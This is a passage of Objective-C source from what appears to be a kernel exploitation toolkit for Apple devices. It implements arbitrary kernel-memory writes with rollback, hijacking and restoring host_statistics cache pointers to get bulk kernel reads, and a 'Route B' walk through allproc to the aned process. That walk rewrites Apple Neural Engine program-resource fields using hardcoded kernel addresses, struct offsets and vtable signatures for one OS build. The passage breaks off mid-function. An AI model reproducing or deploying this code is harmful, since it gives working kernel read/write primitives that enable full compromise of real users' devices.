    // A rejected or early-returning carrier can still publish a store. Put
    // the exact value observed on entry back and prove the rollback.
    NSError *rollbackError = nil;
    KRWModelLoadResult *rollbackZero = nil;
    KRWModelLoadResult *rollbackMax = nil;
    BOOL rollbackIssued = NO;
    const BOOL h12RollbackZero = _target.hwxCPUSubtype == 3 &&
        _target.zeroMapCount == 1 && baseline == 0;
    if (h12RollbackZero) {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    } else if (baseline == UINT64_MAX) {
        rollbackIssued = [self write64MaxAtAddress:address value:baseline
                                         loadResult:&rollbackMax
                                              error:&rollbackError];
    } else if (KRWNeedsH12CleanZero(&_target, baseline)) {
        rollbackIssued = [self write64ExactAtAddress:address value:0
                                               error:&rollbackError] &&
            [self write64MaxAtAddress:address value:baseline
                           loadResult:&rollbackMax error:&rollbackError];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        rollbackIssued = [self composedWrite64AtAddress:address
                                                   value:baseline
                                          zeroLoadResult:&rollbackZero
                                           maxLoadResult:&rollbackMax
                                                   error:&rollbackError];
    } else {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    }
    BOOL rollbackVerified = rollbackIssued &&
        [self waitForBulkReadValue:baseline atAddress:address
                            error:&rollbackError];
    if (rollbackVerified) {
        [self releaseObservedLoadResult:rollbackZero];
        [self releaseObservedLoadResult:rollbackMax];
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write failed: %@; rollback=%@%@",
        writeError.localizedDescription ?: @"carrier or verification failure",
        rollbackVerified ? @"succeeded" : @"failed",
        rollbackError ? [NSString stringWithFormat:@" (%@)",
            rollbackError.localizedDescription] : @""]
                     code:87 error:error];
}

- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error {
    if (size == 0) return YES;
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed buffer write requires an acknowledged session"
                         code:89 error:error];
    }
    uint64_t last = 0;
    if (!input || size > kObservedWriteBufferLimit ||
        !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !KRWIsCanonicalKernelAddress(last)) {
        return [self fail:@"observed buffer write has an invalid range"
                         code:89 error:error];
    }

    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"observed buffer write shadow is too large"
                         code:89 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    if (wordCount > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer snapshot exceeds session budget"
                         code:89 error:error];
    }

    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    if (![self bulkReadAtAddress:shadowStart output:original.mutableBytes
                            size:shadowLength error:error]) {
        return NO;
    }
    [desired setData:original];
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    const uint64_t *originalWords = original.bytes;
    const uint64_t *desiredWords = desired.bytes;
    NSUInteger changedCount = 0;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] != desiredWords[index]) ++changedCount;
    }
    NSUInteger reserve = 0;
    if (__builtin_mul_overflow(changedCount, (NSUInteger)2, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        reserve > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer verification exceeds session budget"
                         code:89 error:error];
    }

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] == desiredWords[index]) continue;
        [attempted addIndex:index];
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self observedWrite64AtAddress:wordAddress
                                      value:desiredWords[index]
                                      error:&operationError]) {
            operationOK = NO;
            break;
        }
    }

    NSMutableData *verification = nil;
    if (operationOK) {
        verification = [NSMutableData dataWithLength:shadowLength];
        operationOK = [self bulkReadAtAddress:shadowStart
                                       output:verification.mutableBytes
                                         size:shadowLength
                                        error:&operationError] &&
            [verification isEqualToData:desired];
        if (!operationOK && !operationError) {
            operationError = [NSError errorWithDomain:KRWBulkErrorDomain code:89
                userInfo:@{NSLocalizedDescriptionKey:
                    @"observed buffer verification mismatch"}];
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            if (![self observedWrite64AtAddress:wordAddress
                                          value:originalWords[index]
                                          error:&oneError]) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        NSMutableData *rolledBackBytes =
            [NSMutableData dataWithLength:shadowLength];
        BOOL rollbackRead = [self bulkReadAtAddress:shadowStart
                                             output:rolledBackBytes.mutableBytes
                                               size:shadowLength
                                              error:&rollbackError];
        rolledBack = rolledBack && rollbackRead &&
            [rolledBackBytes isEqualToData:original];
        return [self fail:[NSString stringWithFormat:
            @"observed buffer write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:89 error:error];
    }

    return YES;
}

#endif

#pragma mark - Bulk session teardown

// Restore both global host_statistics cache data pointers without requiring
// an acknowledged bulk session, and prove the primary pointer dereferences
// cleanly before reporting success. Never runs before a restore attempt, so
// this cannot dereference a pointer field we already suspect is NULL.
- (BOOL)restoreBulkCachePointersWithError:(NSError **)error {
    BOOL ok = YES;
    NSError *firstError = nil;
    if (_bulk.control != 0 && _bulk.originalData != 0) {
        if (![self write64ExactAtAddress:_bulk.control + 0x18
                                   value:_bulk.originalData
                                   error:&firstError]) {
            ok = NO;
        }
    }
    if (_bulk.ackControl != 0 && _bulk.ackOriginalData != 0) {
        NSError *ackError = nil;
        if (![self write64ExactAtAddress:_bulk.ackControl + 0x18
                                   value:_bulk.ackOriginalData
                                   error:&ackError]) {
            ok = NO;
            if (!firstError) firstError = ackError;
        }
    }
    if (ok && _bulk.control != 0) {
        kern_return_t hostReturn = KERN_FAILURE;
        mach_msg_type_number_t hostCount = 0;
        NSData *check = BulkHostStatisticsCacheCopy(
            _target.bulkReadFlavor, _target.bulkReadCount, 1,
            &hostReturn, &hostCount);
        if (!check ||
            check.length != (size_t)_target.bulkReadCount * sizeof(uint32_t)) {
            ok = NO;
            firstError = [NSError errorWithDomain:KRWBulkErrorDomain code:86
                userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:
                        @"restored cache pointer verification failed kr=0x%x count=%u",
                        hostReturn, hostCount]}];
        }
    }
    if (!ok && error) *error = firstError;
    return ok;
}

- (BOOL)endBulkReadSessionWithError:(NSError **)error {
    if (!_bulk.active && !_bulk.restorePending) return YES;

    if (!_bulk.active || !_bulk.ackReady) {
        // Either a pre-prime/partial begin failed before ackReady, or an
        // earlier teardown failed and dropped active routing while leaving
        // restorePending set. Note the ack redirect runs BEFORE ackReady is
        // set, so ackControl+0x18 can also be redirected here and must be
        // restored too. Keep restorePending until restoration succeeds.
        NSError *directError = nil;
        BOOL directRestore = [self restoreBulkCachePointersWithError:&directError];
        _bulk.active = NO;
        _bulk.ackReady = NO;
        _bulk.pointerUncertain = NO;
        _bulk.ackPointerUncertain = NO;
        [self selectRuntimePrimitives];
        if (!directRestore) {
            _bulk.restorePending = YES;
            return [self fail:[NSString stringWithFormat:
                @"bulk partial-session restore failed: %@",
                directError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
        }
        memset(&_bulk, 0, sizeof(_bulk));
        return YES;
    }

    BOOL result = [self performBulkReadSessionTeardownWithError:error];
    if (!result) {
        // Stop routing reads through the half torn down cache, then make one
        // best-effort exact restore of both pointers so a failed rearm or ack
        // step cannot leave a global data pointer at NULL (#263). If recovery
        // also fails, preserve restorePending so endBulkSessionIfActive (and
        // ANE teardown) retries instead of treating _bulk.active == NO as clean.
        _bulk.active = NO;
        _bulk.ackReady = NO;
        NSError *recoveryError = nil;
        if ([self restoreBulkCachePointersWithError:&recoveryError]) {
            memset(&_bulk, 0, sizeof(_bulk));
        } else {
            _bulk.restorePending = YES;
            _bulk.pointerUncertain = YES;
            _bulk.ackPointerUncertain = YES;
        }
    }
    [self selectRuntimePrimitives];
    return result;
}

- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error {
    if (!_bulk.active) return YES;

    NSError *restoreError = nil;
    BOOL restored = [self setBulkReadDataPointer:_bulk.originalData
                                      forceExact:_bulk.pointerUncertain
                                           error:&restoreError];
    if (!restored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk data-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    BOOL ackRestored = YES;
    KRWModelLoadResult *ackRestoreZero = nil;
    KRWModelLoadResult *ackRestoreMax = nil;
    if (_bulk.ackPointerUncertain ||
        _bulk.ackCurrentData != _bulk.ackOriginalData) {
        const BOOL monotonic = !_bulk.ackPointerUncertain &&
            _bulk.ackOriginalData > _bulk.ackCurrentData;
        _bulk.ackPointerUncertain = YES;
        if (monotonic) {
            ackRestored = [self write64MaxAtAddress:
                _bulk.ackControl + 0x18
                                                value:_bulk.ackOriginalData
                                           loadResult:&ackRestoreMax
                                                error:&restoreError];
            if (ackRestored && (_target.zeroMapCount == 2 ||
                _target.acceptsCompletedLoad)) {
                // This cache cannot acknowledge its own pointer. Only H18's
                // asynchronous carrier needs the measured visibility bound.
                usleep(1200 * 1000);
            }
        } else if (BulkUsesComposedExactWrite(&_target) &&
                   _target.zeroMapCount == 1) {
            ackRestored = [self composedWrite64AtAddress:
                _bulk.ackControl + 0x18
                                                   value:_bulk.ackOriginalData
                                          zeroLoadResult:&ackRestoreZero
                                           maxLoadResult:&ackRestoreMax
                                                   error:&restoreError];
        } else {
            ackRestored = [self write64ExactAtAddress:_bulk.ackControl + 0x18
                                           value:_bulk.ackOriginalData
                                           error:&restoreError];
        }
        if (ackRestored) {
            _bulk.ackCurrentData = _bulk.ackOriginalData;
            _bulk.ackPointerUncertain = NO;
            [self releaseObservedLoadResult:ackRestoreZero];
            [self releaseObservedLoadResult:ackRestoreMax];
        }
    }
    if (!ackRestored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    KRWModelLoadResult *ackCurrentResult = nil;
    KRWModelLoadResult *ackLastResult = nil;
    NSError *ackCurrentError = nil;
    NSError *ackLastError = nil;
    BOOL resetAckCurrent = [self zero64AtAddress:_bulk.ackControl + 8
                                      loadResult:&ackCurrentResult
                                           error:&ackCurrentError];
    BOOL resetAckLast = resetAckCurrent &&
        [self zero64AtAddress:_bulk.ackControl
                   loadResult:&ackLastResult error:&ackLastError];
    if (!resetAckLast) {
        NSError *cause = ackCurrentError ?: ackLastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *ackRearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    if (!ackRearmed ||
        ackRearmed.length !=
            (size_t)_target.bulkReadAckCount * sizeof(uint32_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:ackCurrentResult];
    [self releaseObservedLoadResult:ackLastResult];

    KRWModelLoadResult *currentResult = nil;
    KRWModelLoadResult *lastResult = nil;
    NSError *currentError = nil;
    NSError *lastError = nil;
    BOOL resetCurrent = [self zero64AtAddress:_bulk.control + 8
                                   loadResult:&currentResult
                                        error:&currentError];
    BOOL resetLast = resetCurrent &&
        [self zero64AtAddress:_bulk.control
                   loadResult:&lastResult error:&lastError];
    if (!resetLast) {
        NSError *cause = currentError ?: lastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *rearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount, 1,
        &hostReturn, &hostCount);
    size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    if (!rearmed || rearmed.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:currentResult];
    [self releaseObservedLoadResult:lastResult];

    memset(&_bulk, 0, sizeof(_bulk));
    return YES;
}

@end

#pragma mark - Route B: ANE program-table walk + disarm (beta63)

// The family-B bomb: aned's idle-timeout teardown walks the ANE program
// table, and each orphan program's resource carries a slot target baked at
// LOAD time (the SMEAR window's base+0x258 in the probe session). Teardown
// kfree's/derefs that baked field -> panic #18-#24. The disarm route:
//
//   allproc(24B156 link VA) -> p_list walk -> p_comm=="aned"
//     -> proc.task (PAC'd, XNU-stable offset 0x10)
//     -> scan task fields for an ANEClientHintsUserClient (stored vptr
//        PAC(0x8024208)) among the io-table entries
//     -> uc+0x80 -> hints -> hints+0x80 -> container (program table)
//     -> slots@+0x00, mask@+0x08 -> nodes -> program resources
//        (stored vptr PAC(0x801f328))
//     -> scan each resource for the baked slot field (a qword inside the
//        SMEAR window VA band) -> rewrite it to the resource's own VA
//        (per-program distinct kfree target).
//
// Landmarks: kext RE rounds 1-3 (docs/kext-trace-session23.md), allproc
// derived by string-signature matching (tools/symbolication/
// allproc_twin_scan.py). Log-first: every discovery line is emitted; the
// repair pass is budget-capped so a long table can't outrun the bomb fuse.

@implementation KRWContext (RouteB)

static const uint64_t kRouteBAllprocLinkVA   = 0xfffffe000b6fc600ULL;
static const size_t   kRouteBProcListOff     = 0x00;
/* beta70: the 24B156 proc struct is much fatter than XNU-t6000 -- p_comm
   is at +0x558 (proven by the 16:13 run: "toolkitd", "IMDPersistence-
   Agent", "MTLCompilerService", "aned" at proc#130) and p_task lives
   at +0x18 (PAC-signed). p_pid is the low int32 at +0x20 (launchd=1,
   aned=219 in that run). */
static const size_t   kRouteBProcTaskOff     = 0x18;
static const size_t   kRouteBProcPidOff      = 0x20;
static const size_t   kRouteBProcCommOff     = 0x558;
static const uint64_t kRouteBVtableHintsUC   = 0x8024208ULL; /* ANEClientHintsUserClient stored */
static const uint64_t kRouteBVtableHints     = 0x8023c18ULL; /* ANEClientHints stored */
static const uint64_t kRouteBVtableResource  = 0x801f328ULL; /* OSValueObject<ANEProgramResource*> stored */
// beta141: ALL ANE-family vtables (symbols.json 24B156, runtime VA space;
// stored vptr = vtable+0x10). The resource may carry a SIBLING vtable
// (Client/Group/Union/Process/Channel/Request/Map/Command...) -- the
// ProgramResource-only signature missed all of them.
typedef struct { uint64_t stored; const char *name; } RouteBVtableEnt;
static const RouteBVtableEnt kRouteBANEVtables[] = {
    {0x801dee8, "ANEDeviceInterface"},
    {0x801e998, "OSValue<ANEClientResource>"},
    {0x801ebb8, "OSValue<ANEGroupResource>"},
    {0x801ee08, "OSValue<ANEProcess>"},
    {0x801f058, "OSValue<ANEMappedSurfacePR>"},
    {0x801f328, "OSValue<ANEProgramResource>"},
    {0x801f728, "OSValue<ANEResource>"},
    {0x801fad8, "OSValue<ANEUnionResource>"},
    {0x801ff38, "OSValue<ANEChannelMessage>"},
    {0x801ffd8, "OSValue<ANEChannel>"},
    {0x80201d0, "OSValue<ANEInferenceRequest>"},
    {0x80203d0, "OSValue<ANEMapRequest>"},
    {0x8020560, "ANEDriver"},
    {0x8020b50, "H1xANELoadBalancer"},
    {0x8021210, "ANEScheduler"},
    {0x8021360, "ANEClientDeviceWrapper"},
    {0x8021540, "OSValue<ANEClientDevice>"},
    {0x8021648, "ANEClientInterface"},
    {0x8021cd0, "H11ANEInUserClient"},
    {0x8022358, "H11ANEInDirectPathClient"},
    {0x80229e0, "H1xANELoadBalancerClient"},
    {0x8023068, "LBDirectPathClient"},
    {0x8023658, "LBDirectPathClientMeta"},
    {0x8023c18, "ANEClientHints"},
    {0x8024208, "ANEClientHintsUserClient"},
    {0x8024b30, "OSValue<ANEClientDeviceCore>"},
    {0x8024c00, "ANEHWDevice"},
    {0x8025790, "ANEInVMAllocator"},
    {0x8026f58, "OSValue<ANERequest>"},
    {0x8027050, "OSValue<ANERequest>"},
    {0x80270f0, "OSValue<ANERequestEvent>"},
    {0x8027620, "OSValue<ANECommandChannelMessage>"},
    {0x80276c0, "OSValue<ANECommandChannel>"},
    {0x8027790, "ANECoredump"},
    {0x8027930, "OSValue<ANECoredumpSection>"},
    {0x8027a20, "ANEDriverDebugClient"},
    {0x8028318, "OSValue<ANEInDebugParams>"},
    {0x80283b8, "OSValue<ANEInDebugRPCRequest>"},
    {0x8028458, "OSValue<ANEMappedSurface>"},
    {0x8028528, "ANEExclaveProxy"},
    {0x8028bb0, "OSValue<ANEFirmwareCommandBuffer>"},
    {0x8029750, "OSValue<FWPendingRequest>"},
    {0x80297f0, "OSValue<ANEFirmwareCommandState>"},
    {0x8029d28, "OSValue<ANESharedMemorySurfaceParams>"},
    {0x8029968, "FWSharedMemoryRequest"},
};
static const char *RouteBANEVtableName(uint64_t storedVptr, uint64_t slide) {
    for (size_t i = 0;
         i < sizeof(kRouteBANEVtables) / sizeof(kRouteBANEVtables[0]);
         i += 1) {
        if (RouteBVtableHit(storedVptr, kRouteBANEVtables[i].stored, slide))
            return kRouteBANEVtables[i].name;
    }
    return NULL;
}

// beta140: heapObj collector for the ZSWEEP heapobj zones (file-scope:
// the rec-chase loop and the ZSWEEP block live in different scopes).
static uint64_t gRouteBHeapObjs[8];
static NSUInteger gRouteBHeapN = 0;
// beta142: rec[0]+0x18 collectors (the 0xfe1f4e0X-1X raw heap objects --
// the only never-chased heap field in the record array).
static uint64_t gRouteBRec18[16];
static NSUInteger gRouteBRec18N = 0;
// beta143: the cnode record's RAW heap-B fields (+0x18/+0x38 = the
// 0xfe30b2... band -- the band win+0x1528 also points into; the resource
// band per the kext trace's programLoadFromMachoFile heap).
static uint64_t gRouteBHeapB[16];
static NSUInteger gRouteBHeapBN = 0;
// beta144: the raw-heap qwords of the container+0x600 record array
// (chain-0635: +0x618/0x638/0x698/0x6d8/0x6f8/0x738 = 0xfe1e40... band;
// the record's OWN zone, never chased).
static uint64_t gRouteBRecHeap[32];
static NSUInteger gRouteBRecHeapN = 0;
// beta145: the 0xfe2513 band -- the window array's zone (win+0xb70 engine
// head, win+0x1010..0x1510 record-array field, cnode +0x638.. raw heaps,
// chase[1]+0x38). The program-load heap per the kext trace.
static uint64_t gRouteBWinBand[64];
static NSUInteger gRouteBWinBandN = 0;
static void RouteBCollectWinBand(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBWinBandN; i += 1)
        if (gRouteBWinBand[i] == v) return;
    if (gRouteBWinBandN < 64) gRouteBWinBand[gRouteBWinBandN++] = v;
}
// beta146: BAND SWEEP. The window-chase array (win+0x1000..0x1528) and
// the record array (cobj+0x600..0x800) hold ~16+ raw heap objects in the
// 0xfe2f06/0xfe2513/0xfe34d2 band family (chain-0715). Sweep each 0x4000
// page around up to 8 distinct objects: 8 x 2048 = 16k reads (~90 ms).
typedef struct { uint64_t base; } RouteBBandEnt;
static uint64_t gRouteBBandSwept[8];
static NSUInteger gRouteBBandNSwept = 0;
// beta148: the record array's PAC(val) objects (cobj+0x610/0x630/0x650/
// 0x670... = the 0xfe3998/0xfe39a7 band in chain-0723 -- the record's
// value objects, NEVER chased; the +0x18 raw-heap sweep missed them).
static uint64_t gRouteBRecVal[32];
static NSUInteger gRouteBRecValN = 0;
// beta149: the win+0x10xx record-field objects (win+0x1000/0x1028/0x1050/
// 0x1078/0x10a0/0x10c8... = the 0xfe214fc4 band in chain-0738 -- the
// window array's own record objects, NEVER chased; the win-band collector
// missed them because they were filtered as "win neighbourhood"? No --
// they ARE in the window's 0x1000..0x1528 span but the collector runs on
// the window CHASE targets (plausible, non-win-band). The 0xfe214fc4
// objects are plausible but were never collected (the win dump emits them
// but the collector only sees the chase TARGETS). Collect here.
static uint64_t gRouteBRecVal3[32];
static NSUInteger gRouteBRecVal3N = 0;
// beta150: the heapObj +0x08/+0x28/+0x20 next objects (RECQ: heapObj+08
// = 0xfffffe260a05f300 shared by both records; +28 = 0xfffffe260a04ae00;
// +20 = 0xfffffe203e253a60 -- the registration list's next/prev).
// NEVER swept.
static uint64_t gRouteBRecVal4[32];
static NSUInteger gRouteBRecVal4N = 0;
// beta151: the win+0x10xx field-2 objects (win+0x1010/0x1038/0x1060/
// 0x1088... = the 0xfe2ea3 band in chain-0753 -- the window array's
// field-2 objects, NEVER swept; the win-band collector missed them).
static uint64_t gRouteBRecVal5[32];
static NSUInteger gRouteBRecVal5N = 0;
// beta152: the win+0x10xx +0x28-stride field-4 objects (win+0x1020/
// 0x1048/0x1070/0x1098... = PAC'd 0xfe20xx/0xfe34xx objects -- the
// window array's field-4 objects, NEVER swept).
static uint64_t gRouteBRecVal6[32];
static NSUInteger gRouteBRecVal6N = 0;
// beta153: the win+0xb78/+0x1008/+0x1030/+0x1058... +8 objects (the
// 0xfe0037/0xfe0055 band -- the window array's +8 field objects, NEVER
// swept; the win-band collector filtered them as "win neighbourhood"?
// No -- they're 0xfe0037, plausible, but the collector only sees the
// chase TARGETS which skip win-band pointers... actually 0xfe0037 is
// NOT in the window (win=0xfe004e743000). They WERE targets. But the
// chase loop only vtable-checks +0. Collect them here.)
static uint64_t gRouteBRecVal7[32];
static NSUInteger gRouteBRecVal7N = 0;
// beta154: the win+0x10xx +0x10 objects (win+0x1010/0x1038/0x1060/0x1088
// = the 0xfe2518 band in chain-0815 -- the window array's +0x10 field
// objects, NEVER swept; rec5 collected 0x1010/0x1038/0x1060/0x1088 but
// the 0xfe2518 band differs from rec5's 0xfe2eb1 band -- rec5's
// collector ran on the SAME offsets, so why missed? rec5 DID collect
// 0xfe2eb1ee6f80 (chain-0800). chain-0815's 0x1010 = 0xfe25180840c0 --
// rec5 should have it. Unless rec5's n=32 cap filled with earlier
// offsets. Widen: collect ALL 0x10xx values (any offset 0x1000-0x1538).
static uint64_t gRouteBRecVal8[64];
static NSUInteger gRouteBRecVal8N = 0;
static void RouteBCollectRecVal8(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecVal8N; i += 1)
        if (gRouteBRecVal8[i] == v) return;
    if (gRouteBRecVal8N < 64) gRouteBRecVal8[gRouteBRecVal8N++] = v;
}
// beta155: ALL plausible heap objects in win+0x0..0x2000 (the whole
// window -- every field, every band). The win+0xb70 engine head, the
// win+0x10xx record fields, the win+0x15xx tail. Sweep the first 48
// each +/-0x100.
static uint64_t gRouteBWinAll[48];
static NSUInteger gRouteBWinAllN = 0;
static void RouteBCollectWinAll(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBWinAllN; i += 1)
        if (gRouteBWinAll[i] == v) return;
    if (gRouteBWinAllN < 48) gRouteBWinAll[gRouteBWinAllN++] = v;
}
// beta156: the SLOT objects (probe node slot=3..29 -> the 0xfe003b37/
// 0xfe003b3a band in chain-0830). The node walk reads node+0x18 (handle,
// code) and the resourceOffsets {08,10,20,28,30} (all PAC'd slots-array
// values -> BAIL). The OBJECTS THEMSELVES were never vtable-checked.
static uint64_t gRouteBNodeObjs[32];
static NSUInteger gRouteBNodeObjsN = 0;
static void RouteBCollectNodeObjs(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBNodeObjsN; i += 1)
        if (gRouteBNodeObjs[i] == v) return;
    if (gRouteBNodeObjsN < 32)
        gRouteBNodeObjs[gRouteBNodeObjsN++] = v;
}
// beta157: the win+0x1528/0x1530/0x1538 objects (the 0xfe30a8/0xfe31ae
// band in chain-0815/0830 -- the window array's TAIL objects, NEVER
// swept; the win-band collector's 64-cap filled before the tail).
static uint64_t gRouteBWinTail[16];
static NSUInteger gRouteBWinTailN = 0;
static void RouteBCollectWinTail(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBWinTailN; i += 1)
        if (gRouteBWinTail[i] == v) return;
    if (gRouteBWinTailN < 16) gRouteBWinTail[gRouteBWinTailN++] = v;
}
// beta158: the RECORD-array field-2 objects (cobj+0x610/0x630/0x650/
// 0x670... = the 0xfe3998/0xfe39a7/0xfe5138 band family -- the record's
// field-2 objects, NEVER swept; recval collected them but the 32-cap
// filled with earlier offsets).
static uint64_t gRouteBRecF2[32];
static NSUInteger gRouteBRecF2N = 0;
static void RouteBCollectRecF2(uint64_t v) {
    uint64_t c = RouteBStripPAC(v);
    if (!RouteBPointerPlausible(c)) return;
    uint64_t band = (c >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecF2N; i += 1)
        if (gRouteBRecF2[i] == c) return;
    if (gRouteBRecF2N < 32) gRouteBRecF2[gRouteBRecF2N++] = c;
}
// beta159: the RECORD-array field-3 objects (cobj+0x618/0x638/0x658/
// 0x678... = the 0xfe2e97 band in chain-0852 -- the record's field-3
// objects, NEVER swept; RECSWEEP collected them (gRouteBRec18) but only
// the first 16, and the 32-cap here is fresh).
static uint64_t gRouteBRecF3[32];
static NSUInteger gRouteBRecF3N = 0;
static void RouteBCollectRecF3(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecF3N; i += 1)
        if (gRouteBRecF3[i] == v) return;
    if (gRouteBRecF3N < 32) gRouteBRecF3[gRouteBRecF3N++] = v;
}
// beta160: the container's heapObj band. The container (win+0xb70) sits
// in band 0xfe1a (chain-0906) -- the heapObj band (0xfe1e/0xfe2e) is
// ADJACENT. Collect the container + 0x2000..0x20000 range around it and
// sweep the 0x4000 pages.
static uint64_t gRouteBContBand[8];
static NSUInteger gRouteBContBandN = 0;
static void RouteBCollectContBand(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBContBandN; i += 1)
        if (gRouteBContBand[i] == v) return;
    if (gRouteBContBandN < 8) gRouteBContBand[gRouteBContBandN++] = v;
}
static void RouteBCollectRecVal7(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecVal7N; i += 1)
        if (gRouteBRecVal7[i] == v) return;
    if (gRouteBRecVal7N < 32) gRouteBRecVal7[gRouteBRecVal7N++] = v;
}
static void RouteBCollectRecVal6(uint64_t v) {
    uint64_t c = RouteBStripPAC(v);
    if (!RouteBPointerPlausible(c)) return;
    uint64_t band = (c >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecVal6N; i += 1)
        if (gRouteBRecVal6[i] == c) return;
    if (gRouteBRecVal6N < 32) gRouteBRecVal6[gRouteBRecVal6N++] = c;
}
static void RouteBCollectRecVal5(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecVal5N; i += 1)
        if (gRouteBRecVal5[i] == v) return;
    if (gRouteBRecVal5N < 32) gRouteBRecVal5[gRouteBRecVal5N++] = v;
}
static void RouteBCollectRecVal4(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecVal4N; i += 1)
        if (gRouteBRecVal4[i] == v) return;
    if (gRouteBRecVal4N < 32) gRouteBRecVal4[gRouteBRecVal4N++] = v;
}
static void RouteBCollectRecVal3(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecVal3N; i += 1)
        if (gRouteBRecVal3[i] == v) return;
